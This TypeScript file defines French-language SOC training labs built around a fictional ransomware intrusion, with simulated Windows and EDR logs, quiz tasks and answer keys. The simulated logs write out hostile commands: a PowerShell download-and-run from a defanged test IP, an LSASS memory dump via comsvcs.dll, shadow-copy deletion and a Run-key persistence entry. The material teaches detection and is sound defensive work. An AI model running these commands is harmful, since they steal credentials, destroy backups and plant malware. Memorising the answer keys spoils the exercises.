import type { Row } from "@/lib/minispl";
import type { Lab } from "@/lib/types";

/**
 * « Opération Facture » : quatre labs SOC autour d'une même attaque fictive (14/10/2026, heures UTC).
 * m.durand ouvre un faux PDF (raccourci LNK) sur PC-COMPTA-07 ; l'implant vole en mémoire les identifiants
 * de l'administrateur adm.martin, connecté plus tôt pour un dépannage ; l'attaquant rebondit vers les serveurs
 * avec PsExec et prépare un rançongiciel. Adresses, domaines et hash sont fictifs.
 */

// Journaux de sécurité Windows centralisés dans le SIEM.
const ev = (
  _time: string,
  host: string,
  EventCode: number,
  user: string,
  extra: Partial<Record<"src_ip" | "Logon_Type" | "service_name" | "process" | "command_line", string | number>> = {},
): Row => ({ _time: `2026-10-14 ${_time}`, host, EventCode, user, ...extra });

const logon = (time: string, host: string, user: string, src_ip: string, Logon_Type = 3) => ev(time, host, 4624, user, { src_ip, Logon_Type });
const failed = (time: string, host: string, user: string, src_ip: string) => ev(time, host, 4625, user, { src_ip, Logon_Type: 3 });

const wineventlog: Row[] = [
  failed("02:00:01", "SRV-FILE01", "svc_backup", "10.20.1.50"),
  failed("02:00:31", "SRV-FILE01", "svc_backup", "10.20.1.50"),
  failed("02:01:01", "SRV-FILE01", "svc_backup", "10.20.1.50"),
  failed("02:01:31", "SRV-FILE01", "svc_backup", "10.20.1.50"),
  failed("02:02:01", "SRV-FILE01", "svc_backup", "10.20.1.50"),
  failed("02:02:31", "SRV-FILE01", "svc_backup", "10.20.1.50"),
  failed("08:00:58", "SRV-DC01", "m.durand", "10.20.4.17"),
  logon("08:01:12", "SRV-DC01", "m.durand", "10.20.4.17"),
  failed("08:03:30", "SRV-DC01", "s.bernard", "10.20.4.22"),
  logon("08:03:40", "SRV-DC01", "s.bernard", "10.20.4.22"),
  logon("08:05:02", "SRV-FILE01", "m.durand", "10.20.4.17"),
  logon("08:07:15", "SRV-FILE01", "s.bernard", "10.20.4.22"),
  failed("08:10:20", "SRV-DC01", "l.petit", "10.20.5.31"),
  logon("08:10:33", "SRV-DC01", "l.petit", "10.20.5.31"),
  logon("08:12:48", "SRV-APP02", "l.petit", "10.20.5.31"),
  logon("08:30:05", "SRV-DC01", "adm.martin", "10.20.9.5"),
  logon("08:31:22", "SRV-APP02", "adm.martin", "10.20.9.5", 10),
  ev("08:40:00", "SRV-FILE01", 4688, "SYSTEM", { process: "C:\\Windows\\System32\\svchost.exe", command_line: "svchost.exe -k netsvcs" }),
  logon("08:45:10", "SRV-HR01", "s.bernard", "10.20.4.22"),
  logon("09:02:00", "SRV-FILE01", "adm.martin", "10.20.9.5"),
  ev("09:15:00", "SRV-APP02", 4697, "adm.martin", { service_name: "AppUpdater" }),
  ev("09:20:04", "SRV-APP02", 4688, "adm.martin", { process: "C:\\Program Files\\AppUpdater\\update-svc.exe", command_line: "update-svc.exe --check" }),
  logon("09:40:12", "PC-COMPTA-07", "adm.martin", "10.20.9.5", 10),
  logon("10:12:30", "SRV-FILE01", "l.petit", "10.20.5.31"),
  logon("10:52:10", "SRV-DC01", "adm.martin", "10.20.4.17"),
  logon("10:52:41", "SRV-FILE01", "adm.martin", "10.20.4.17"),
  ev("10:53:05", "SRV-FILE01", 4697, "adm.martin", { service_name: "PSEXESVC" }),
  ev("10:53:06", "SRV-FILE01", 4688, "adm.martin", { process: "C:\\Windows\\PSEXESVC.exe", command_line: "PSEXESVC.exe" }),
  ev("10:54:12", "SRV-FILE01", 4688, "adm.martin", { process: "C:\\Windows\\System32\\vssadmin.exe", command_line: "vssadmin delete shadows /all /quiet" }),
  logon("10:55:30", "SRV-APP02", "adm.martin", "10.20.4.17"),
  logon("10:56:02", "SRV-HR01", "adm.martin", "10.20.4.17"),
  ev("10:56:30", "SRV-HR01", 4697, "adm.martin", { service_name: "PSEXESVC" }),
  ev("10:57:45", "SRV-HR01", 4688, "adm.martin", { process: "C:\\Windows\\System32\\cmd.exe", command_line: 'cmd.exe /c net group "Admins du domaine" /domain' }),
  logon("11:10:44", "SRV-FILE01", "s.bernard", "10.20.4.22"),
  logon("11:20:05", "SRV-DC01", "l.petit", "10.20.5.31"),
];

const siemLab: Lab = {
  id: "lab-siem-hunt",
  title: "Chasse dans le SIEM : un administrateur qui rebondit",
  moduleId: "soc-siem",
  level: "intermediaire",
  minutes: 25,
  summary: "Écrire de vraies requêtes de type SPL pour démêler le bruit, repérer un compte volé et suivre son déplacement.",
  context:
    "Opération Facture, épisode 1. Le SIEM affiche une alerte « vssadmin delete shadows » sur SRV-FILE01. Tu as accès aux journaux de sécurité Windows de la journée : écris tes requêtes, exécute-les (Ctrl+Entrée), puis vérifie.",
  artifact: {
    title: "Index disponible",
    content: `Index : wineventlog · journaux de sécurité Windows du 14/10/2026 (heures UTC) · ${wineventlog.length} événements
Champs : _time, host, EventCode, user, src_ip, Logon_Type, service_name, process, command_line

Postes et serveurs utiles
  10.20.9.5   PAW-ADM01     poste d'administration d'adm.martin (administrateur du domaine)
  10.20.4.17  PC-COMPTA-07  poste de m.durand (comptabilité)
  10.20.1.50  SRV-BACKUP    serveur de sauvegarde

Syntaxe disponible (sous-ensemble de SPL)
  index=wineventlog EventCode=4625 user=adm.*     filtres : = != > < * AND OR NOT ( )
  | stats count by user            | stats dc(host) AS serveurs
  | where count > 3                | table _time, host, user, command_line
  | sort -count     | head 5       | dedup host       | top user       | rename user AS compte`,
  },
  dataset: {
    index: "wineventlog",
    fields: ["_time", "host", "EventCode", "user", "src_ip", "Logon_Type", "service_name", "process", "command_line"],
    rows: wineventlog,
  },
  tasks: [
    {
      id: "echecs",
      prompt: "Commence par le bruit : compte les échecs de connexion (EventCode 4625) par compte, et ne garde que les comptes qui en ont plus de 3.",
      type: "query",
      answers: ["index=wineventlog EventCode=4625 | stats count by user | where count > 3"],
      check: { column: "user", values: ["svc_backup"] },
      hints: ["Filtre sur EventCode=4625, puis « | stats count by user »."],
      explanation: "svc_backup échoue 6 fois. Le stats doit venir avant le where : c'est lui qui crée le champ count.",
    },
    {
      id: "bruit",
      prompt: "Ces échecs de svc_backup sont-ils une attaque ?",
      type: "choice",
      options: [
        "Du bruit : mot de passe périmé, nouvel essai toutes les 30 s",
        "Une force brute lancée depuis Internet sur ce compte",
        "Une pulvérisation de mots de passe sur tous les comptes",
        "Un déplacement latéral réalisé avec ce compte de service",
      ],
      answers: [0],
      hints: ["Regarde l'adresse source et l'intervalle entre deux échecs."],
      explanation: "Source interne (le serveur de sauvegarde), même compte, intervalle fixe de 30 secondes à 2 h du matin : un job de sauvegarde au mot de passe expiré. À corriger, mais ce n'est pas l'incident.",
    },
    {
      id: "sources",
      prompt: "adm.martin est administrateur du domaine : il ne devrait se connecter que depuis son poste d'administration. Liste les adresses IP sources de ses connexions réussies (4624), avec leur nombre.",
      type: "query",
      answers: ["index=wineventlog EventCode=4624 user=adm.martin | stats count by src_ip"],
      check: { column: "src_ip", values: ["10.20.9.5", "10.20.4.17"] },
      hints: ["Deux filtres (EventCode et user), puis un stats count par src_ip."],
      explanation: "Deux sources : 10.20.9.5 (son poste d'administration, normal) et 10.20.4.17.",
    },
    {
      id: "intrus",
      prompt: "Quelle adresse ne correspond pas à son poste d'administration ?",
      type: "text",
      answers: ["10.20.4.17"],
      placeholder: "adresse IP",
      hints: ["Compare avec la liste des postes de l'énoncé."],
      explanation: "10.20.4.17, c'est PC-COMPTA-07, le poste de m.durand. Un compte du Tier 0 utilisé depuis un poste utilisateur, c'est l'empreinte d'identifiants volés.",
    },
    {
      id: "rebond",
      prompt: "Sur combien de serveurs différents adm.martin s'est-il connecté depuis 10.20.4.17 ? Renvoie ce nombre dans une colonne nommée serveurs.",
      type: "query",
      answers: ["index=wineventlog EventCode=4624 user=adm.martin src_ip=10.20.4.17 | stats dc(host) AS serveurs"],
      check: { column: "serveurs", values: [4] },
      hints: ["dc(champ) compte les valeurs distinctes ; AS renomme la colonne."],
      explanation: "4 serveurs en cinq minutes (SRV-DC01, SRV-FILE01, SRV-APP02, SRV-HR01) : un déplacement latéral rapide, typique d'un attaquant outillé.",
    },
    {
      id: "psexec",
      prompt: "Sur quels serveurs le service PSEXESVC a-t-il été installé (EventCode 4697) ? Affiche au moins la colonne host.",
      type: "query",
      answers: ["index=wineventlog EventCode=4697 service_name=PSEXESVC | table _time, host, user"],
      check: { column: "host", values: ["SRV-FILE01", "SRV-HR01"] },
      hints: ["Attention, un autre service légitime a aussi été installé ce jour-là : filtre sur service_name."],
      explanation: "PsExec installe le service PSEXESVC sur la cible pour y exécuter des commandes à distance (T1569.002). Le service AppUpdater, installé à 9 h depuis le poste d'administration, est de la maintenance normale.",
    },
    {
      id: "vssadmin",
      prompt: "Retrouve la ligne de commande lancée sur SRV-FILE01 qui annonce un rançongiciel : les créations de processus (4688) de ce serveur dont la ligne de commande contient vssadmin.",
      type: "query",
      answers: ['index=wineventlog EventCode=4688 host=SRV-FILE01 command_line="*vssadmin*" | table _time, user, command_line'],
      check: { column: "command_line", values: ["vssadmin delete shadows /all /quiet"] },
      hints: ["Le joker * s'utilise dans la valeur : command_line=\"*vssadmin*\"."],
      explanation: "Supprimer les clichés instantanés empêche la restauration (T1490) : c'est l'étape qui précède presque toujours le chiffrement.",
    },
    {
      id: "priorite",
      prompt: "Quelle est la priorité immédiate ?",
      type: "choice",
      options: [
        "Isoler les 3 machines touchées et désactiver adm.martin",
        "Restaurer SRV-FILE01 depuis la dernière sauvegarde",
        "Réinitialiser uniquement le mot de passe de m.durand",
        "Attendre la fin de l'analyse avant toute action",
      ],
      answers: [0],
      hints: ["Le chiffrement peut commencer d'une minute à l'autre."],
      explanation: "On contient d'abord : isolement de PC-COMPTA-07, SRV-FILE01 et SRV-HR01, désactivation du compte volé. Restaurer avant d'avoir chassé l'attaquant, c'est le laisser recommencer.",
    },
  ],
};

const edrLab: Lab = {
  id: "lab-edr-tree",
  title: "Arbre de processus d'un poste infecté",
  moduleId: "soc-edr",
  level: "intermediaire",
  minutes: 15,
  summary: "Lire la télémétrie EDR d'un poste : vecteur d'entrée, implant, persistance, vol d'identifiants.",
  context:
    "Opération Facture, épisode 2. L'EDR a levé une alerte « accès mémoire LSASS » sur PC-COMPTA-07, le poste de m.durand. Voici l'arbre de processus reconstitué par l'EDR.",
  artifact: {
    title: "EDR · PC-COMPTA-07 · CORP\\m.durand · 14/10/2026 (heures UTC)",
    content: `09:40:12  Ouverture de session RDP : CORP\\adm.martin depuis PAW-ADM01 (dépannage d'imprimante, fermée à 09:58)

10:38:12  explorer.exe (PID 4120)
10:38:14  └─ powershell.exe (PID 6812)  -nop -w hidden -c "iwr hxxp://203.0.113.80/u.png -OutFile C:\\Users\\Public\\update.exe; Start-Process C:\\Users\\Public\\update.exe"
              ↳ lancé par : Facture_2026.pdf.lnk, ouvert depuis Facture_2026.zip (pièce jointe Outlook)
10:38:21     └─ update.exe (PID 7024)  C:\\Users\\Public\\update.exe · non signé · SHA256 9f2c…a71b
10:38:22        ├─ reg.exe (PID 7110)  add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d C:\\Users\\Public\\update.exe /f
10:39:05        ├─ réseau : cdn-update-check.net:443, toutes les 60 s, 312 octets envoyés
10:44:31        ├─ rundll32.exe (PID 7388)  C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\l.dmp full
                │      (PID 712 = lsass.exe)
10:46:02        └─ cmd.exe (PID 7512)  /c whoami /groups & net group "Admins du domaine" /domain

10:44:35  [EDR] Alerte « accès à la mémoire de LSASS »`,
  },
  tasks: [
    {
      id: "vecteur",
      prompt: "Comment l'utilisateur a-t-il déclenché l'infection ?",
      type: "choice",
      options: [
        "En ouvrant un raccourci LNK déguisé en PDF, dans un ZIP",
        "En activant les macros d'un document Word reçu par e-mail",
        "En visitant un site web piégé avec son navigateur",
        "En branchant une clé USB infectée sur son poste",
      ],
      answers: [0],
      hints: ["Regarde la ligne « lancé par »."],
      explanation: "Facture_2026.pdf.lnk : un raccourci qui affiche une icône de PDF et lance PowerShell. C'est le parent explorer.exe qui le trahit : pas de Word ni de navigateur dans la chaîne.",
    },
    {
      id: "implant",
      prompt: "Où le programme malveillant a-t-il été déposé (chemin complet) ?",
      type: "text",
      answers: ["C:\\Users\\Public\\update.exe", "C:/Users/Public/update.exe", "Users\\Public\\update.exe"],
      placeholder: "C:\\…",
      hints: ["C'est l'argument de -OutFile."],
      explanation: "C:\\Users\\Public est accessible en écriture à tous les utilisateurs : un dossier de dépôt classique, à surveiller.",
    },
    {
      id: "persistance",
      prompt: "Quelle persistance l'implant met-il en place ?",
      type: "choice",
      options: [
        "Une valeur dans la clé de registre Run (Updater)",
        "Une tâche planifiée lancée à l'ouverture de session",
        "Un service Windows démarré avec le système",
        "Un abonnement WMI à un événement du système",
      ],
      answers: [0],
      hints: ["Regarde ce que fait reg.exe."],
      explanation: "HKCU\\…\\CurrentVersion\\Run, valeur Updater : l'implant se relance à chaque ouverture de session de m.durand (T1547.001).",
    },
    {
      id: "minidump",
      prompt: "Que fait la commande rundll32.exe comsvcs.dll, MiniDump 712 … full ?",
      type: "choice",
      options: [
        "Elle copie la mémoire de LSASS pour voler des secrets",
        "Elle crée un point de restauration complet du système",
        "Elle installe une DLL de persistance dans le registre",
        "Elle envoie un rapport de plantage complet à Microsoft",
      ],
      answers: [0],
      hints: ["Le PID 712 est indiqué juste en dessous."],
      explanation: "comsvcs.dll, une DLL légitime de Windows, sait écrire la mémoire d'un processus dans un fichier : un LOLBin classique pour vider LSASS.",
    },
    {
      id: "attack",
      prompt: "Quel identifiant de technique MITRE ATT&CK correspond à ce vol d'identifiants ?",
      type: "text",
      answers: ["T1003.001", "T1003"],
      placeholder: "T…",
      hints: ["Famille OS Credential Dumping, sous-technique LSASS Memory."],
      explanation: "T1003.001, OS Credential Dumping : LSASS Memory.",
    },
    {
      id: "admin",
      prompt: "Comment l'attaquant a-t-il pu obtenir des identifiants d'administrateur du domaine depuis ce poste ?",
      type: "choice",
      options: [
        "adm.martin s'y était connecté plus tôt pour un dépannage",
        "m.durand fait partie du groupe Admins du domaine",
        "Le contrôleur de domaine était vulnérable à distance",
        "Le mot de passe d'adm.martin était écrit dans un fichier",
      ],
      answers: [0],
      hints: ["Lis la première ligne de l'extrait."],
      explanation: "La session RDP d'adm.martin à 09:40 a laissé ses identifiants dans LSASS. C'est exactement ce que le tiering interdit : un compte du Tier 0 ne se connecte jamais sur un poste de travail.",
    },
    {
      id: "ioc",
      prompt: "Quels indicateurs ajoutes-tu au blocage et à la recherche sur le parc ? (plusieurs réponses)",
      type: "multi",
      options: ["203.0.113.80", "cdn-update-check.net", "Le hash SHA256 de update.exe", "comsvcs.dll", "explorer.exe"],
      answers: [0, 1, 2],
      hints: ["Deux de ces éléments sont des fichiers légitimes de Windows."],
      explanation: "L'IP de téléchargement, le domaine du serveur de commande et le hash de l'implant. Bloquer comsvcs.dll ou explorer.exe casserait Windows : on détecte leur usage détourné, on ne les bannit pas.",
    },
    {
      id: "chasse",
      prompt: "Quelle chasse lances-tu ensuite sur tout le parc ?",
      type: "choice",
      options: [
        "Chercher la valeur Run « Updater » et le hash d'update.exe",
        "Lister tous les postes qui ont exécuté explorer.exe ce jour",
        "Rechercher les connexions RDP sortantes vers Internet",
        "Supprimer comsvcs.dll de tous les postes, par précaution",
      ],
      answers: [0],
      hints: ["Cherche ce qui est propre à cet implant."],
      explanation: "La persistance et le hash sont spécifiques à l'implant : les retrouver ailleurs révèle d'autres postes infectés, même sans alerte.",
    },
  ],
};

const forensicLab: Lab = {
  id: "lab-forensic-timeline",
  title: "Chronologie d'une compromission",
  moduleId: "soc-forensic",
  level: "avance",
  minutes: 20,
  summary: "Remettre dans l'ordre des artefacts de sources et de fuseaux différents, et en tirer les faits.",
  context:
    "Opération Facture, épisode 3. PC-COMPTA-07 a été isolé et ses artefacts collectés (copie de travail, hash vérifié). Ils arrivent en vrac, et une source n'est pas en UTC.",
  artifact: {
    title: "Artefacts collectés sur PC-COMPTA-07 (dans le désordre)",
    content: `[Prefetch]   UPDATE.EXE-6A1F2C39.pf        dernière exécution 2026-10-14 10:38:21 UTC · exécutions : 1
[Proxy]      2026-10-14 12:38:16 (heure de Paris, UTC+2)  GET hxxp://203.0.113.80/u.png  200  1 482 752 octets
[$MFT]       C:\\Users\\Public\\update.exe   $SI créé : 2021-03-09 14:02:11 · $FN créé : 2026-10-14 10:38:19 UTC
[Sécurité]   4624 type 10 · CORP\\adm.martin depuis 10.20.9.5 · 2026-10-14 09:40:12 UTC
[Registre]   NTUSER.DAT (m.durand) · Run\\Updater = C:\\Users\\Public\\update.exe · clé écrite à 2026-10-14 10:38:22 UTC
[EDR]        Poste isolé par le SOC · 2026-10-14 11:02:10 UTC
[Outlook]    Pièce jointe Facture_2026.zip enregistrée · 2026-10-14 10:37:58 UTC
[Sysmon 10]  update.exe → lsass.exe · GrantedAccess 0x1fffff · 2026-10-14 10:44:31 UTC
[Prefetch]   POWERSHELL.EXE-920BCE0B.pf    dernière exécution 2026-10-14 10:38:14 UTC · exécutions : 3
[$MFT]       C:\\Users\\Public\\l.dmp        $SI créé : 2026-10-14 10:44:33 UTC · 58 Mo
[EDR]        Alerte « accès à la mémoire de LSASS » · 2026-10-14 10:44:35 UTC`,
  },
  tasks: [
    {
      id: "utc",
      prompt: "Convertis l'heure de l'entrée du proxy en UTC (format HH:MM:SS).",
      type: "text",
      answers: ["10:38:16"],
      placeholder: "HH:MM:SS",
      hints: ["UTC+2 : on retire deux heures."],
      explanation: "12:38:16 à Paris = 10:38:16 UTC, deux secondes après le lancement de PowerShell. Sans cette conversion, le téléchargement semblerait avoir lieu deux heures après l'infection.",
    },
    {
      id: "premier",
      prompt: "Quel est le premier artefact de l'attaque elle-même ?",
      type: "choice",
      options: [
        "La pièce jointe Facture_2026.zip enregistrée (10:37:58)",
        "La connexion RDP d'adm.martin sur le poste (09:40:12)",
        "L'exécution de POWERSHELL.EXE selon le Prefetch (10:38:14)",
        "Le téléchargement de u.png dans le proxy (12:38:16)",
      ],
      answers: [0],
      hints: ["Range tout en UTC ; la connexion d'adm.martin est légitime."],
      explanation: "La connexion d'adm.martin est antérieure mais légitime (dépannage) : c'est elle qui a laissé ses identifiants en mémoire, pas un geste de l'attaquant. L'attaque commence avec l'enregistrement de la pièce jointe.",
    },
    {
      id: "timestomp",
      prompt: "Que révèlent les deux dates de création d'update.exe dans la MFT ?",
      type: "choice",
      options: [
        "Du timestomping : le fichier a été antidaté pour paraître ancien",
        "Le fichier existait depuis 2021 et a été modifié le 14 octobre",
        "Une simple différence de fuseau horaire entre $SI et $FN",
        "Une restauration depuis une sauvegarde qui date de 2021",
      ],
      answers: [0],
      hints: ["$SI se modifie facilement, $FN beaucoup moins."],
      explanation: "$FN (10:38:19, cohérent avec le téléchargement) dit la vérité ; $SI a été falsifié en 2021 pour que le fichier paraisse installé depuis longtemps (T1070.006).",
    },
    {
      id: "execution",
      prompt: "Quel artefact prouve qu'update.exe a bien été exécuté, et pas seulement déposé ?",
      type: "choice",
      options: [
        "Le fichier Prefetch UPDATE.EXE-6A1F2C39.pf",
        "L'entrée de la MFT pour C:\\Users\\Public\\update.exe",
        "Le téléchargement de u.png dans les journaux du proxy",
        "La pièce jointe Facture_2026.zip enregistrée par Outlook",
      ],
      answers: [0],
      hints: ["Lequel de ces artefacts n'existe que si le programme a tourné ?"],
      explanation: "Le Prefetch est créé à l'exécution (avec un compteur et les dates). La MFT et le proxy prouvent seulement que le fichier existe ou a été téléchargé.",
    },
    {
      id: "duree",
      prompt: "Combien de minutes se sont écoulées entre l'exécution de PowerShell et l'isolement du poste ? (arrondi à la minute)",
      type: "number",
      answers: [24],
      tolerance: 1,
      hints: ["De 10:38:14 à 11:02:10."],
      explanation: "23 min 56 s. L'alerte LSASS est tombée à 10:44:35 : 18 minutes ont séparé l'alerte de l'isolement, assez pour que l'attaquant rebondisse vers les serveurs (épisode 1). Le temps de réponse compte autant que la détection.",
    },
    {
      id: "dump",
      prompt: "Quel fichier du disque faut-il saisir en priorité, car il contient des identifiants volés ?",
      type: "text",
      answers: ["C:\\Users\\Public\\l.dmp", "l.dmp", "C:/Users/Public/l.dmp"],
      placeholder: "chemin ou nom du fichier",
      hints: ["Il a été créé deux secondes après l'accès à LSASS."],
      explanation: "l.dmp est le vidage de LSASS : il contient les secrets de toutes les sessions présentes. On le saisit comme preuve (hash, chaîne de conservation) ; ce qu'il contient doit être considéré comme volé.",
    },
    {
      id: "comptes",
      prompt: "Quels comptes faut-il considérer comme compromis ? (plusieurs réponses)",
      type: "multi",
      options: ["m.durand", "adm.martin", "krbtgt (domaine entier)", "s.bernard"],
      answers: [0, 1, 2],
      hints: ["Qui avait une session sur le poste ? Et qu'a fait l'attaquant ensuite, avec quel niveau de droits ?"],
      explanation: "m.durand (utilisateur du poste) et adm.martin (session RDP) étaient dans LSASS. Avec un administrateur du domaine et une connexion sur SRV-DC01, il faut supposer un golden ticket possible : double réinitialisation de krbtgt. s.bernard n'a jamais été sur ce poste.",
    },
  ],
};

const yaraLab: Lab = {
  id: "lab-yara-rule",
  title: "Écrire une règle YARA sans faux positif",
  moduleId: "soc-malware",
  level: "avance",
  minutes: 15,
  summary: "Choisir des motifs propres à une famille de malware et une condition qui détecte les variantes sans toucher aux fichiers légitimes.",
  context:
    "Opération Facture, épisode 4. Un second implant a été trouvé sur SRV-HR01. Tu dois écrire une règle YARA qui retrouve toute la famille sur le parc, sans déclencher sur les logiciels légitimes.",
  artifact: {
    title: "Extraits de quatre fichiers collectés",
    content: `Fichier A · C:\\Users\\Public\\update.exe (PC-COMPTA-07) · 182 Ko · SHA256 9f2c…a71b
  En-tête : 4D 5A (MZ) · imports : kernel32.dll (VirtualAllocEx, WriteProcessMemory, CreateRemoteThread), winhttp.dll
  Chaînes : "cdn-update-check.net"  "/gate.php"  "Global\\FactureUpd2026"  "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)"  "kernel32.dll"

Fichier B · C:\\ProgramData\\svc\\upd.exe (SRV-HR01) · 176 Ko · SHA256 41d7…09ce
  En-tête : 4D 5A (MZ) · imports : kernel32.dll (VirtualAllocEx, WriteProcessMemory, CreateRemoteThread), winhttp.dll
  Chaînes : "img-cdn-sync.com"  "/gate.php"  "Global\\FactureUpd2026"  "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)"  "kernel32.dll"

Fichier C · C:\\Program Files\\AppUpdater\\update-svc.exe (SRV-APP02) · logiciel légitime, signé · SHA256 c03a…7f12
  En-tête : 4D 5A (MZ) · imports : kernel32.dll (CreateFileW, ReadFile), winhttp.dll
  Chaînes : "updates.appupdater-vendor.com"  "/check.php"  "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)"  "kernel32.dll"

Fichier D · C:\\Users\\m.durand\\Documents\\notes_reunion.txt · 2 Ko
  Texte : "rappel : le domaine cdn-update-check.net est bloqué au proxy depuis ce matin"

Variables à ta disposition
  $gate    = "/gate.php" ascii wide
  $mutex   = "Global\\\\FactureUpd2026" ascii wide
  $ua      = "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)" ascii
  $domaine = "cdn-update-check.net" ascii wide`,
  },
  tasks: [
    {
      id: "hash",
      prompt: "Pourquoi bloquer le hash du fichier A ne suffit-il pas ?",
      type: "choice",
      options: [
        "Le fichier B, de la même famille, a un hash différent",
        "Un hash SHA256 ne peut pas être bloqué par un EDR",
        "Le hash change à chaque redémarrage du poste infecté",
        "Le fichier A est signé, son hash est donc approuvé",
      ],
      answers: [0],
      hints: ["Compare les hash de A et de B."],
      explanation: "Recompiler ou modifier un octet suffit à changer le hash (bas de la pyramide de la douleur). Une règle YARA décrit la famille, pas un fichier.",
    },
    {
      id: "motifs",
      prompt: "Quelles chaînes sont de bons motifs pour cette famille ? (plusieurs réponses)",
      type: "multi",
      options: ['"/gate.php"', '"Global\\FactureUpd2026"', '"Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)"', '"kernel32.dll"', '"cdn-update-check.net"'],
      answers: [0, 1],
      hints: ["Un bon motif est présent dans A et B, et absent de C et D."],
      explanation: "/gate.php et le mutex sont dans A et B, et nulle part ailleurs. Le user-agent est aussi dans le logiciel légitime C, kernel32.dll est dans presque tous les exécutables, et le domaine change entre A et B (et apparaît dans la note D).",
    },
    {
      id: "ua",
      prompt: "Une règle n'utilise que $ua, avec la condition « $ua ». Que détecte-t-elle à tort ?",
      type: "choice",
      options: [
        "Le fichier C, un logiciel légitime et signé",
        "Le fichier D, une simple note au format texte",
        "Aucun : ce user-agent est propre à cette famille",
        "Seulement le fichier B, à cause de son domaine",
      ],
      answers: [0],
      hints: ["Cherche ce user-agent dans les quatre extraits."],
      explanation: "Le vieux user-agent d'Internet Explorer 7 est utilisé aussi par AppUpdater : la règle déclencherait sur un logiciel légitime de SRV-APP02.",
    },
    {
      id: "domaine",
      prompt: "Une règle cherche seulement $domaine. Que détecte-t-elle, et que rate-t-elle ?",
      type: "choice",
      options: [
        "Elle détecte A et la note D, mais rate le fichier B",
        "Elle détecte A et B, mais rate la note texte D",
        "Elle détecte uniquement A, sans aucun faux positif",
        "Elle détecte A, B et C sans faire de distinction",
      ],
      answers: [0],
      hints: ["Quel domaine utilise B ? Et que contient D ?"],
      explanation: "B utilise un autre domaine : il passe sous le radar. La note D, qui cite le domaine, déclenche à tort. Une infrastructure change vite : c'est un motif faible.",
    },
    {
      id: "mz",
      prompt: "Pourquoi ajouter « uint16(0) == 0x5A4D » à la condition ?",
      type: "choice",
      options: [
        "Pour ne viser que les exécutables Windows (en-tête MZ)",
        "Pour exiger une taille de fichier inférieure à 2 Mo",
        "Pour vérifier la signature numérique de l'éditeur",
        "Pour chercher la chaîne « MZ » n'importe où dans le fichier",
      ],
      answers: [0],
      hints: ["0x5A4D, lu en petit-boutiste, ce sont les octets 4D 5A."],
      explanation: "La règle ne s'applique qu'aux fichiers qui commencent par MZ : la note D et tous les documents sont exclus d'office, et l'analyse est plus rapide.",
    },
    {
      id: "condition",
      prompt: "Quelle condition est la meilleure pour cette famille ?",
      type: "choice",
      options: [
        "uint16(0) == 0x5A4D and $gate and $mutex",
        "$gate or $mutex or $ua or $domaine",
        "uint16(0) == 0x5A4D and ($ua or $gate)",
        "filesize < 2MB and $domaine and $ua",
      ],
      answers: [0],
      hints: ["Elle doit détecter A et B, et ni C ni D."],
      explanation: "En-tête MZ + deux motifs propres à la famille : A et B sont détectés, C et D ne le sont pas. Les « or » trop larges ramènent C ou D, et le domaine fait rater B.",
    },
    {
      id: "mutex",
      prompt: "Quel identifiant te permet aussi de chercher l'implant en mémoire, sur les postes où il tourne ?",
      type: "text",
      answers: ["Global\\FactureUpd2026", "FactureUpd2026"],
      placeholder: "nom du mutex",
      hints: ["Un objet que le programme crée pour ne pas se lancer deux fois."],
      explanation: "Le mutex Global\\FactureUpd2026 est créé par chaque instance en cours d'exécution : les EDR et les outils comme Volatility (windows.handles) permettent de le chercher sur tout le parc.",
    },
  ],
};

export const socLabs: Lab[] = [siemLab, edrLab, forensicLab, yaraLab];
